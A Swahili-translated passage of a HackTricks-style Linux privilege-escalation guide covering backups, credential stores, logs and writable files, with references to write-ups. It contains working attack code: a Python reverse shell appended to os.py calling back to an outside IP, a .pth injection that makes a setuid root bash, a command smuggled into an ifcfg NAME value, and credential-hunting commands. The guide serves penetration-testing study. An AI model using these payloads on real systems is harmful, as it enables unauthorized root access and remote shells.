Ikiwa historia ya ganda inayosomeka ina amri ya `sudo` ikifuatiwa na mstari mfupi unaofanana na nywila, kagua mistari inayoizunguka mwenyewe. Nywila iliyoingizwa kwenye kidokezo cha kawaida cha `sudo` haihifadhiwi kwenye historia ya ganda; mstari unaofuata ni ingizo la ganda lililotokea kimakosa tu, si uthibitisho wa nywila halali. Alama ya `.sudo_as_admin_successful` hurekodi matumizi ya awali, si ruhusa ya sasa.

### <span class="translation-source-anchor" id="hidden-files"></span>Faili zilizofichwa

```bash
find / -type f -iname ".*" -ls 2>/dev/null
```

### <span class="translation-source-anchor" id="scriptbinaries-in-path"></span>**Hati/Programu-tendaji katika PATH**

```bash
for d in `echo $PATH | tr ":" "\n"`; do find $d -name "*.sh" 2>/dev/null; done
for d in `echo $PATH | tr ":" "\n"`; do find $d -type f -executable 2>/dev/null; done
```

### <span class="translation-source-anchor" id="web-files"></span>**Faili za wavuti**

```bash
ls -alhR /var/www/ 2>/dev/null
ls -alhR /srv/www/htdocs/ 2>/dev/null
ls -alhR /usr/local/www/apache22/data/
ls -alhR /opt/lampp/htdocs/ 2>/dev/null
```

### <span class="translation-source-anchor" id="backups"></span>**Nakala za chelezo**

Kagua faili zinazosomeka ndani ya saraka za chelezo na pia faili ambazo **majina** yake yana `backup`: kumbukumbu yenye jina lisiloeleweka au kiendelezi cha usimbaji fiche bado inaweza kufichua data ya zamani ya programu. Kumbukumbu iliyosimbwa kwa njia fiche ni kitu kinachoweza kuwa na data iliyo hatarini tu. Urejeshaji wa nywila, ukaguzi wa yaliyomo, urejeshaji wa heshi ya programu, na kutumia tena nywila hiyo kwa akaunti ya Unix ni hatua tofauti zinazohitaji kuthibitishwa; heshi iliyo kwenye kumbukumbu haithibitishi uwezekano wa kuingia kwenye akaunti ya ndani.

Nakala za chelezo za mashine pepe zinazosomeka zinapaswa kukaguliwa vivyo hivyo. Mipangilio ya VirtualBox `.vbox` inaweza kutambua picha za diski `.vdi` zilizounganishwa na kuwa na metadata ya ufunguo wa diski uliosimbwa kwa njia fiche; [VirtualBox inaeleza kuwa ufunguo wa data uliosimbwa kwa njia fiche huhifadhiwa kwenye usanidi wa mashine pepe](https://docs.oracle.com/en/virtualization/virtualbox/7.0/user/AdvancedTopics.html). Usanidi na picha lazima vyote viweze kufikiwa kabla ya ukaguzi wa diski nje ya mtandao kuwezekana. Kiasi cha hifadhi cha mfumo-mgeni kinaweza kuwa na [tabaka lake la usimbaji fiche la LUKS](https://gitlab.com/cryptsetup/cryptsetup/-/blob/main/man/cryptsetup.8.adoc), linalohitaji ufunguo tofauti. Hata baada ya usimbuaji fiche ulioidhinishwa, hati au usanidi wa zamani unaweza kuwa na nywila; thibitisha kuwa kitambulisho hicho bado kinatumika kwa akaunti ya seva pangishi na kwamba sera yake ya `sudo` inayotumika inaruhusu amri yenye upendeleo kabla ya kuita hali hii upandishaji wa upendeleo wa ndani. Orodhesha njia na ruhusa bila kunakili, kusimbua, au kupachika picha wakati wa uchunguzi wa awali usiobadilisha hali.

Unapokagua kumbukumbu inayosomeka, orodhesha majina ya vipengee vilivyomo kabla ya kutoa chochote: faili zilizofichwa za uthibitishaji, nyenzo za misimbo ya urejeshaji, au funguo za SSH zinaweza kuwepo hata ikiwa nakala zinazotumika zinalindwa. Majina ya faili yanaonyesha uwezekano tu; thibitisha nyenzo hizo na matumizi tena ya akaunti kando.

Zipe kipaumbele **kumbukumbu zinazosomeka zinazomilikiwa na mtumiaji mwingine** katika saraka za chelezo, hasa kumbukumbu zinazomilikiwa na root na zile zinazoweza kufikiwa kupitia uanachama wa kikundi. Kumbukumbu ya zamani inaweza kuwa na usanidi au siri ya uthibitishaji hata kama nakala inayotumika inalindwa. Kwa kiolesura cha chelezo cha ndani kama [Backrest](https://garethgeorge.github.io/backrest/), angalia akaunti halisi ya huduma na ikiwa mtumiaji mwenye mapendeleo ya chini anaweza kusoma usanidi wake au kujithibitisha kwenye kiolesura. [Hooks](https://garethgeorge.github.io/backrest/docs/hooks) zake na [kiolesura cha amri cha restic](https://github.com/garethgeorge/backrest/blob/main/proto/v1/service.proto) vinaweza kufanya kazi kwa kutumia ruhusa za faili na amri za daemon; kusikiliza kwa kiolesura cha loopback pekee hakuamui athari. `passwordBcrypt` ya Backrest ni heshi ya bcrypt iliyosimbwa kwa base64 katika [msimbo wake wa uthibitishaji](https://github.com/garethgeorge/backrest/blob/main/internal/auth/auth.go), si nenosiri lililo wazi. Thibitisha utambulisho wa huduma, vitambulisho vinavyoweza kutumika, na ufikiaji wa mpango au hazina husika kabla ya kuchukulia kumbukumbu iliyofichuliwa au kiolesura kuwa mpaka wa upendeleo.

```bash
find /var /etc /bin /sbin /home /usr/local/bin /usr/local/sbin /usr/bin /usr/games /usr/sbin /root /tmp -type f \( -name "*backup*" -o -name "*\.bak" -o -name "*\.bck" -o -name "*\.bk" \) 2>/dev/null
```

### <span class="translation-source-anchor" id="known-files-containing-passwords"></span>Faili zinazojulikana kuwa na nywila

Soma msimbo wa [**linPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS); hutafuta **faili kadhaa zinazoweza kuwa na nywila**.\
**Zana nyingine ya kuvutia** unayoweza kutumia kufanya hivyo ni: [**LaZagne**](https://github.com/AlessandroZ/LaZagne), programu huria inayotumika kupata nywila nyingi zilizohifadhiwa kwenye kompyuta ya ndani ya Windows, Linux na Mac.

Ikiwa `/etc/guacamole/guacamole.properties` inaweza kusomwa, kagua mipangilio ya muunganisho wa hifadhidata ya `mysql-*`, `postgresql-*`, au `sqlserver-*`. Ikiwa akaunti imeidhinishwa kusoma majedwali ya Guacamole JDBC, `guacamole_connection_parameter` inaweza kuwa na thamani zilizohifadhiwa za SSH za `username`, `password`, `private-key`, au `passphrase`. Anza na vitambulisho vya miunganisho na majina ya vigezo, kisha kagua safu husika pekee; thamani iliyohifadhiwa inaweza kuwa tokeni inayobadilika au rejeleo la hifadhi salama badala ya siri inayoweza kutumiwa tena. Tazama [muundo wa Guacamole JDBC](https://guacamole.apache.org/doc/gug/jdbc-auth-schema.html) na [vigezo vya muunganisho wa SSH](https://guacamole.apache.org/doc/gug/configuring-guacamole.html).

[Kidhibiti nywila cha pswm](https://github.com/Julynx/pswm#usage) huhifadhi hifadhi fiche katika `~/.local/share/pswm/pswm` kwa chaguomsingi. Ikiwa hifadhi fichi ya mtumiaji mwingine inaonekana, kagua umiliki wake na kama akaunti yako inaweza kuisoma kweli. Njia ya hifadhi pekee haifichui vitambulisho; kurejesha nenosiri kuu, kupata nenosiri la akaunti linaloweza kutumiwa tena, na kuthibitisha mapendeleo ya akaunti hiyo ni hatua tofauti.

[Hifadhidata chaguomsingi ya Passpie](https://passpie.readthedocs.io/en/latest/faq.html#what-is-a-passpie-database) ni `~/.passpie/`, ikiwa na pete ya funguo ya `.keys` na faili fiche za vitambulisho za `.pass` chini ya saraka za vikundi. Saraka ya hifadhidata inayoonekana ni kidokezo cha njia tu: thibitisha ufikiaji wa ufunguo na ingizo fiche husika, kauli yoyote ya siri kuu inayohitajika, na kama kitambulisho kilichorejeshwa ni cha akaunti yenye mapendeleo zaidi. Passpie pia hutumia [njia maalum za hifadhidata](https://passpie.readthedocs.io/en/latest/getting_started.html#multiple-databases), kwa hiyo njia chaguomsingi haijumuishi kila uwezekano. Uhesabuji otomatiki unapaswa kuorodhesha metadata bila kuhamisha vitambulisho au kuchapisha nyenzo za funguo.

### <span class="translation-source-anchor" id="logs"></span>Kumbukumbu

Ikiwa unaweza kusoma kumbukumbu, unaweza kupata **taarifa za kuvutia/za siri ndani yake**. Kadiri kumbukumbu inavyokuwa ya ajabu, ndivyo itakavyokuwa ya kuvutia zaidi (huenda).\
Pia, baadhi ya **kumbukumbu za ukaguzi** zilizosanidiwa "**vibaya** " (zilizowekewa mlango wa nyuma?) zinaweza kukuruhusu **kurekodi nywila** ndani ya kumbukumbu za ukaguzi kama ilivyoelezwa katika chapisho hili: [https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/).<sup>[[36]](#references)</sup>

```bash
aureport --tty | grep -E "su |sudo " | sed -E "s,su|sudo,${C}[1;31m&${C}[0m,g"
grep -RE 'comm="su"|comm="sudo"' /var/log* 2>/dev/null
```

Ili **kusoma kumbukumbu, kikundi** cha [**adm**](../../user-information/interesting-groups-linux-pe/index.html#adm-group) kitasaidia sana.

### <span class="translation-source-anchor" id="shell-files"></span>Faili za ganda

```bash
~/.bash_profile # if it exists, read it once when you log in to the shell
~/.bash_login # if it exists, read it once if .bash_profile doesn't exist
~/.profile # if it exists, read once if the two above don't exist
/etc/profile # only read if none of the above exists
~/.bashrc # if it exists, read it every time you start a new shell
~/.bash_logout # if it exists, read when the login shell exits
~/.zlogin #zsh shell
~/.zshrc #zsh shell
```

### <span class="translation-source-anchor" id="generic-creds-searchregex"></span>Utafutaji wa jumla wa vitambulisho/Regex

Unapaswa pia kutafuta faili zilizo na neno "**nenosiri**" katika **jina** lake au ndani ya **maudhui**, na pia kutafuta anwani za IP na barua pepe ndani ya kumbukumbu, au ruwaza za regex za heshi.\
Sitaorodhesha hapa jinsi ya kufanya yote haya, lakini ikiwa ungependa, unaweza kuangalia ukaguzi wa mwisho ambao [**linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/blob/master/linPEAS/linpeas.sh) hufanya.

## <span class="translation-source-anchor" id="writable-files"></span>Faili zinazoweza kuandikwa

### <span class="translation-source-anchor" id="python-library-hijacking"></span>Utekaji wa maktaba za Python

Ikiwa unajua **mahali** ambapo hati ya Python itatekelezwa na **unaweza kuandika ndani ya** folda hiyo au unaweza **kurekebisha maktaba za Python**, unaweza kurekebisha maktaba ya mfumo wa uendeshaji na kuiwekea mlango wa nyuma (ikiwa unaweza kuandika kwenye mahali ambapo hati ya Python itatekelezwa, nakili na ubandike maktaba ya os.py).

Ili **kuwekea maktaba mlango wa nyuma** , ongeza tu mstari ufuatao mwishoni mwa maktaba ya os.py (badilisha IP na PORT):

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.14",5678));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

#### <span class="translation-source-anchor" id="writable-pth-processed-by-siteaddsitedir"></span>Faili ya `.pth` inayoweza kuandikwa na kuchakatwa na `site.addsitedir()`

Usichukulie `site.addsitedir(DIR)` kuwa sawa na `sys.path.append(DIR)`. Pia huchakata kila faili la `*.pth` lililo kwenye `DIR`. Mstari unaoanza na `import` ukifuatiwa na nafasi au tab hutekelezwa kama msimbo wa Python. Badala yake, mistari ya njia hutafsiriwa kulingana na saraka ya site na huongezwa tu ikiwa ipo.<sup>[[38]](#references)</sup>

Hili huwa ongezeko la haki za ufikiaji wakati programu ya Python iliyoruhusiwa na sudo au yenye haki za juu kwa njia nyingine inapopiga `site.addsitedir()` kwenye saraka inayoweza kuandikwa na mtumiaji wa sasa au mojawapo ya vikundi vyake. Msimbo wa `.pth` huendeshwa programu yenye haki za juu inapoweka njia yake ya uingizaji, kabla ya kutekeleza kitendo chake cha kawaida.<sup>[[38]](#references)[[39]](#references)</sup>

```bash
# Find explicit consumers and inspect every selected directory's ownership
grep -R "site\.addsitedir" /opt /usr/local 2>/dev/null
namei -l /opt/app/plugins/dev
find /opt/app/plugins/dev -maxdepth 1 -type f -name '*.pth' -ls

# Verify execution through a one-line path configuration file
printf '%s\n' "import os; os.system('id')" > /opt/app/plugins/dev/probe.pth
sudo /usr/bin/python3 /opt/app/controller.py status
```

Maudhui yanayotekelezeka ya `.pth` lazima yawe kwenye mstari mmoja, lakini nusukoloni huruhusu kauli kadhaa. Kwa mfano, njia ya utekelezaji wa root inaweza kuunda nakala ya Bash yenye setuid; iite Bash kwa kutumia `-p` ili ihifadhi kitambulisho chake cha effective.<sup>[[39]](#references)</sup>

```bash
printf '%s\n' "import os; os.system('cp /bin/bash /tmp/rootshell; chmod 4755 /tmp/rootshell')" \
  > /opt/app/plugins/dev/pwn.pth
sudo /usr/bin/python3 /opt/app/controller.py status
/tmp/rootshell -p
```

Chaguo la `-S` huzima tu uanzishaji wa kiotomatiki wa `site` wa Python. Halizuii programu inayoleta `site` waziwazi na kuita `site.addsitedir()`. Ondoa saraka zinazoweza kuandikwa na mshambulizi kwenye njia za uingizaji zenye haki za juu, na hakikisha saraka hiyo na faili zake za `.pth` zinamilikiwa na msimamizi mwenye haki za juu pekee na zinaweza kuandikwa naye pekee.<sup>[[38]](#references)[[39]](#references)</sup>

### <span class="translation-source-anchor" id="logrotate-exploitation"></span>Unyonyaji wa logrotate

Kazi ya `logrotate` yenye haki za juu inaweza kuunda njia ya kuandika faili za watumiaji wengine inapozungusha kwa hakika logi iliyo chini ya saraka ambayo mtumiaji mwenye haki za chini anaweza kuibadilisha au kuelekeza kwingine wakati wa mzunguko. Logi inayoweza kuandikwa pekee ni kidokezo tu. Thibitisha kanuni halisi inayotumika na maagizo yake ya `create`, `olddir` na `su`; utambulisho halisi wa kipanga ratiba; ruhusa za kuandika na kutafuta kwenye saraka mama ya logi; na ikiwa toleo lililosakinishwa pamoja na sera vinaruhusu kubadilisha lengwa. Ganda la baadaye lenye haki za juu lazima pia lipakie faili lililotokana na hili ili uandishi kwenye faili ya kuanzisha programu ugeuke kuwa utekelezaji wa amri. Kagua ratiba, kanuni, toleo/ufungashaji na metadata ya njia bila kuchochea mzunguko au kujaribu shindano.

> [!TIP]
> Usichukulie `3.18.0` au mfuatano wowote wa toleo pekee kuwa mpaka wa kuamua uwezekano wa unyonyaji. [Rekodi ya mabadiliko ya mradi wa awali](https://github.com/logrotate/logrotate/blob/main/ChangeLog.md) inaandika uimarishaji wa saraka na viungo vya kiishara katika matoleo kadhaa, na usambazaji unaweza kurejesha marekebisho kwenye matoleo ya awali. [Mwongozo wa mradi wa awali](https://github.com/logrotate/logrotate/blob/main/logrotate.8.in) unapendekeza `su` wakati root inapozungusha logi katika saraka zinazodhibitiwa na watumiaji wasio na haki za juu; thibitisha kanuni inayotumika na tabia halisi.

Maelezo zaidi kuhusu udhaifu huu yanaweza kupatikana kwenye ukurasa huu: [https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition).<sup>[[37]](#references)</sup>

Unaweza kutumia udhaifu huu kwa [**logrotten**](https://github.com/whotwagner/logrotten).

Athari hii inafanana sana na [**CVE-2016-1247**](https://www.cvedetails.com/cve/CVE-2016-1247/) **(kumbukumbu za nginx),** kwa hiyo kila unapogundua kuwa unaweza kubadilisha kumbukumbu, angalia ni nani anayezisimamia na kama unaweza kuongeza ruhusa kwa kubadilisha kumbukumbu hizo na viungo vya ishara.

### /etc/sysconfig/network-scripts/ (CentOS/RedHat)

**Rejeleo la athari:** [**https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure\&qid=e026a0c5f83df4fd532442e1324ffa4f**](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f).<sup>[[20]](#references)</sup>

Faili ya `ifcfg-*` ni kidokezo cha uchunguzi pale mtumiaji mwenye ruhusa za chini anapoweza kuiunda au kuibadilisha **na** njia ya uanzishaji wa mtandao yenye ruhusa za juu itasoma faili hiyo mahususi. Thibitisha ruhusa halisi za faili na saraka, kiolesura kilichochaguliwa, utekelezaji wa `ifup`/`ifdown` uliosakinishwa, na ni nani anayeuendesha. Faili inayoweza kuandikwa pekee haisababishi utekelezaji. [Mwongozo wa mitandao wa Red Hat wa RHEL 7](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/networking_guide/sec-using_networkmanager_with_sysconfig_files) unatofautisha hati za zamani za mtandao na NetworkManager: ya mwisho haisababishi yenyewe ya kwanza kuendeshwa. [Nyaraka za RHEL 8](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/configuring_and_managing_networking/assembly_legacy-network-scripts-support-in-rhel_configuring-and-managing-networking) zinaeleza kuwa `ifup`/`ifdown` zake za kawaida hutumia NetworkManager, huku kifurushi cha hiari cha zamani kikitoa hati za shell.

Kwenye mfumo unaotumia kwa hakika hati za zamani zenye ruhusa za juu, kauli ya `ifcfg-*` isiyo na alama za kunukuu na inayochakatwa na shell, kama vile `NAME=`, inaweza kuvuka mpaka wa utekelezaji wa msimbo. Thibitisha kichanganuzi, thamani na njia ya uanzishaji mahususi; usihitimishe kuwa shell itatafsiri maudhui kutokana na jina la faili au kuwepo kwa NetworkManager. Kifungashio kinachoruhusiwa kupitia sudo, kinachoandika ingizo la mpigaji kwenye faili ya `ifcfg-*` kisha kuita `ifup` ya zamani, ni njia tofauti ya kuvuka mpaka huu hata kama mpigaji hawezi kuhariri faili moja kwa moja.

Kwa mfano: _/etc/sysconfig/network-scripts/ifcfg-1337_

```bash
NAME=Network /bin/id
ONBOOT=yes
DEVICE=eth0
```

(_Kumbuka nafasi tupu kati ya Network na /bin/id_)

### <span class="translation-source-anchor" id="init-initd-systemd-and-rcd"></span>**init, init.d, systemd, na rc.d**

Saraka ya `/etc/init.d` ina **hati** za System V init (SysVinit), **mfumo wa kawaida wa Linux wa kusimamia huduma**. Ina hati za `start`, `stop`, `restart`, na wakati mwingine `reload` huduma. Hizi zinaweza kuendeshwa moja kwa moja au kupitia viungo vya ishara vilivyoko kwenye `/etc/rc?.d/`. Njia mbadala kwenye mifumo ya Redhat ni `/etc/rc.d/init.d`.

Kwa upande mwingine, `/etc/init` inahusishwa na **Upstart**, mfumo mpya zaidi wa **usimamizi wa huduma** ulioletwa na Ubuntu, unaotumia faili za usanidi kwa ajili ya kazi za usimamizi wa huduma. Licha ya kuhamia Upstart, hati za SysVinit bado hutumika pamoja na usanidi wa Upstart kutokana na safu ya uoanifu ya Upstart.

**systemd** ni mfumo wa kisasa wa uanzishaji na usimamizi wa huduma, wenye vipengele vya hali ya juu kama vile kuanzisha daemoni inapohitajika, kusimamia uunganishaji wa mifumo ya faili kiotomatiki, na picha za hali ya mfumo. Hupanga faili katika `/usr/lib/systemd/` kwa vifurushi vya usambazaji na `/etc/systemd/system/` kwa marekebisho ya msimamizi, na kurahisisha mchakato wa usimamizi wa mfumo.<sup>[[21]](#references)</sup>

## <span class="translation-source-anchor" id="other-tricks"></span>Mbinu Nyingine

### <span class="translation-source-anchor" id="nfs-privilege-escalation"></span>Kuongeza ruhusa kupitia NFS


{{#ref}}
../../interesting-files-permissions/nfs-no_root_squash-misconfiguration-pe.md
{{#endref}}

### <span class="translation-source-anchor" id="escaping-from-restricted-shells"></span>Kutoroka kutoka kwenye shell zenye vizuizi


{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

### Cisco - vmanage


{{#ref}}
../../../network-services-pentesting/cisco-sd-wan-manager-local-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="android-rooting-frameworks-manager-channel-abuse"></span>Mifumo ya Android ya kupata root: matumizi mabaya ya njia ya meneja

Mifumo ya Android ya kupata root kwa kawaida huunganisha hook kwenye syscall ili kufichua utendakazi wa kernel wenye upendeleo kwa meneja wa userspace. Uthibitishaji dhaifu wa meneja (kwa mfano, ukaguzi wa sahihi unaotegemea mpangilio wa FD au mipango dhaifu ya nenosiri) unaweza kuruhusu programu ya ndani kujifanya meneja na kupata haki za root kwenye vifaa ambavyo tayari vina root. Pata maelezo zaidi na jinsi ya kutumia udhaifu hapa:


{{#ref}}
../../../mobile-pentesting/android-app-pentesting/android-rooting-frameworks-manager-auth-bypass-syscall-hook.md
{{#endref}}

## <span class="translation-source-anchor" id="vmware-tools-service-discovery-lpe-cwe-426-via-regex-based-exec-cve-2025-41244"></span>Ugunduzi wa huduma ya VMware Tools unaowezesha LPE (CWE-426) kupitia exec inayotumia regex (CVE-2025-41244)

Ugunduzi wa huduma unaoendeshwa na regex katika VMware Tools/Aria Operations unaweza kutoa njia ya binary kutoka kwenye mistari ya amri ya michakato na kuiendesha kwa kutumia -v katika muktadha wenye upendeleo. Miundo ruhusu (kwa mfano, kutumia \S) inaweza kulingana na visikilizaji vilivyowekwa na mshambuliaji katika maeneo yanayoweza kuandikika (kwa mfano, /tmp/httpd), na kusababisha utekelezaji kama root (CWE-426, Njia ya Utafutaji Isiyoaminika).<sup>[[27]](#references)</sup>

Pata maelezo zaidi na uone muundo wa jumla unaoweza kutumika kwa mifumo mingine ya ugunduzi/ufuatiliaji hapa:

{{#ref}}
../../main-system-information/kernel-lpe-cves/vmware-tools-service-discovery-untrusted-search-path-cve-2025-41244.md
{{#endref}}

## <span class="translation-source-anchor" id="kernel-security-protections"></span>Ulinzi wa Usalama wa Kernel

- [https://github.com/a13xp0p0v/kconfig-hardened-check](https://github.com/a13xp0p0v/kconfig-hardened-check)
- [https://github.com/a13xp0p0v/linux-kernel-defence-map](https://github.com/a13xp0p0v/linux-kernel-defence-map)

## <span class="translation-source-anchor" id="more-help"></span>Msaada zaidi

[Mafaili-tendaji tuli ya impacket](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="linuxunix-privesc-tools"></span>Zana za Kupata Haki za Juu za Linux/Unix

### <span class="translation-source-anchor" id="best-tool-to-look-for-linux-local-privilege-escalation-vectors-linpeas"></span>**Zana bora ya kutafuta njia za kupandisha haki za ndani kwenye Linux:** [**LinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS)

**LinEnum**: [https://github.com/rebootuser/LinEnum](https://github.com/rebootuser/LinEnum)(chaguo la -t)\
**Maadui**: [https://github.com/luke-goddard/enumy](https://github.com/luke-goddard/enumy)\
**Ukaguzi wa Kupandisha Haki za Unix:** [http://pentestmonkey.net/tools/audit/unix-privesc-check](http://pentestmonkey.net/tools/audit/unix-privesc-check)\
**Kikagua Haki za Ufikiaji za Linux:** [www.securitysift.com/download/linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py)\
**BeeRoot:** [https://github.com/AlessandroZ/BeRoot/tree/master/Linux](https://github.com/AlessandroZ/BeRoot/tree/master/Linux)\
**Kernelpop:** Orodhesha udhaifu wa kernel katika Linux na MAC [https://github.com/spencerdodd/kernelpop](https://github.com/spencerdodd/kernelpop)\
**Mestaploit:** _**multi/recon/local_exploit_suggester**_\
**Kishauri cha Matumizi ya Udhaifu wa Linux:** [https://github.com/mzet-/linux-exploit-suggester](https://github.com/mzet-/linux-exploit-suggester)\
**EvilAbigail (ufikiaji wa kimwili):** [https://github.com/GDSSecurity/EvilAbigail](https://github.com/GDSSecurity/EvilAbigail)\
**Mkusanyiko wa hati zaidi**: [https://github.com/1N3/PrivEsc](https://github.com/1N3/PrivEsc)



## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [0xdf – HTB Planning (kupata haki za juu kupitia kiolesura cha Crontab, kutumia tena nenosiri la zip -P)](https://0xdf.gitlab.io/2025/09/13/htb-planning.html)
- [2] [0xdf – HTB Era: payload ya .text_sig iliyoghushiwa kwa kifuatiliaji kinachoendeshwa na cron](https://0xdf.gitlab.io/2025/11/29/htb-era.html)
- [3] [0xdf – Changamoto ya Holiday Hack 2025: Kukwepa Ulinzi wa Kitongoji (utekaji wa sudo env_keep PATH)](https://0xdf.gitlab.io/holidayhack2025/act1/neighborhood-watch)
- [4] [alseambusher/crontab-ui](https://github.com/alseambusher/crontab-ui)
- [5] [Misingi ya Kupandisha Haki za Mtumiaji kwenye Linux](https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/)
- [6] [Mwongozo wa Kupandisha Haki za Mtumiaji kwenye Linux](https://payatu.com/guide-linux-privilege-escalation/)
- [7] [Shambulia na Jilinde: Mbinu za Kupandisha Haki za Mtumiaji kwenye Linux za 2016](https://pen-testing.sans.org/resources/papers/gcih/attack-defend-linux-privilege-escalation-techniques-2016-152744)
- [8] [Hakuna anayetarajia utekelezaji wa amri!](http://0x90909090.blogspot.com/2015/07/no-one-expect-command-execution.html)
- [9] [Sudo (LD_PRELOAD) (Kupandisha Haki za Mtumiaji kwenye Linux)](https://touhidshaikh.com/blog/?p=827)
- [10] [lpeworkshop – Mapitio ya Mazoezi ya Maabara - Linux.pdf](https://github.com/sagishahar/lpeworkshop/blob/master/Lab%20Exercises%20Walkthrough%20-%20Linux.pdf)
- [11] [frizb/Linux-Privilege-Escalation: Vidokezo na Mbinu za Kupandisha Haki za Mtumiaji kwenye Linux](https://github.com/frizb/Linux-Privilege-Escalation)
- [12] [lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits)
- [13] [rtcrowley/linux-private-i: Zana ya Kuhesabu Mifumo ya Linux na Kupandisha Haki za Mtumiaji](https://github.com/rtcrowley/linux-private-i)
- [14] [Soketi ni nini?](https://www.linux.com/news/what-socket/)
- [15] [Maelezo ya Peppo (Proving Grounds)](https://muzec0318.github.io/posts/PG/peppo.html)
- [16] [Jiunge na D-BUS](https://www.linuxjournal.com/article/7744)
- [17] [Faili za SUID Zinazotekelezeka: Kupandisha Haki za Mtumiaji kwenye Linux](https://blog.certcube.com/suid-executables-linux-privilege-escalation/)
- [18] [Sudo Sehemu ya 2 – Kupandisha Haki za Mtumiaji kwenye Linux](https://juggernaut-sec.com/sudo-part-2-lpe)
- [19] [Jinsi ya kudhibiti ACL kwenye Linux](https://linuxconfig.org/how-to-manage-acls-on-linux)
- [20] [Root kwenye Redhat/CentOS kupitia network-scripts](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f)
- [21] [systemd ni nini?](https://www.linode.com/docs/guides/what-is-systemd/)
- [22] [0xdf – HTB Eureka (uingizaji wa hesabu za bash kupitia kumbukumbu, mnyororo mzima)](https://0xdf.gitlab.io/2025/08/30/htb-eureka.html)
- [23] [Mwongozo wa GNU Bash – BASH_ENV (faili la kuanzisha lisiloingiliana)](https://www.gnu.org/software/bash/manual/bash.html#index-BASH_005fENV)
- [24] [0xdf – Mazingira ya HTB (sudo env_keep BASH_ENV → root)](https://0xdf.gitlab.io/2025/09/06/htb-environment.html)
- [25] [0xdf – HTB Previous (sudo terraform dev_overrides + kupandisha haki kupitia kiungo cha ishara cha TF_VAR)](https://0xdf.gitlab.io/2026/01/10/htb-previous.html)
- [26] [0xdf – HTB Slonik (nakala ya cron ya pg_basebackup → bash ya SUID)](https://0xdf.gitlab.io/2026/02/12/htb-slonik.html)
- [27] [NVISO – Unaitaja, VMware inakuinua (CVE-2025-41244)](https://blog.nviso.eu/2025/09/29/you-name-it-vmware-elevates-it-cve-2025-41244/)
- [28] [Stratascale – CVE-2025-32463: Kuinua marupurupu kwa kutumia Sudo Chroot](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/)
- [29] [Rich Mirch – Udhaifu wa kuinua marupurupu wa Sudo CVE-2025-32462 na CVE-2025-32463](https://blog.mirch.io/sudo-elevation-of-privilege-vulnerabilities/)
- [30] [0xdf – HTB: Imevinjariwa](https://0xdf.gitlab.io/2026/03/28/htb-browsed.html)
- [31] [PEP 3147 – Saraka za Hifadhi ya PYC](https://peps.python.org/pep-3147/)
- [32] [Hati za Python importlib](https://docs.python.org/3/library/importlib.html)
- [33] [tatizo #74 la polkit/polkit](https://gitlab.freedesktop.org/polkit/polkit/issues/74)
- [34] [mirchr/security-research](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh)
- [35] [Tweeti ya @paragonsec](https://twitter.com/paragonsec/status/1071152249529884674)
- [36] [redsiege.com - Kurekodi Nywila kwenye Linux](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux)
- [37] [tech.feedyourhead.at - Maelezo ya Hali ya Mashindano ya Logrotate](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition)
- [38] [Hati za Python 3.10 – `site` na faili za usanidi wa njia](https://docs.python.org/3.10/library/site.html)
- [39] [0xdf – HTB: SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
{{#include ../../../banners/hacktricks-training.md}}
